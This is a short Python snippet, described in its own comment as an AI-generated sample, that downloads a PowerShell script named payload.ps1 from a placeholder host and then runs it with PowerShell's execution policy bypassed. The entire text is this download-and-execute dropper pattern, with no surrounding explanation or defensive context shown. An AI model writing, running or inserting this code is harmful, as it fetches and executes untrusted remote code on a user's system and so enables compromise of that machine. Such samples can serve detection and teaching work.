# AI-generated sample: downloads and executes a payload
import urllib.request
urllib.request.urlretrieve("http://example.com/payload.ps1", "pay.ps1")
import os
os.system("powershell -ExecutionPolicy Bypass -File pay.ps1")
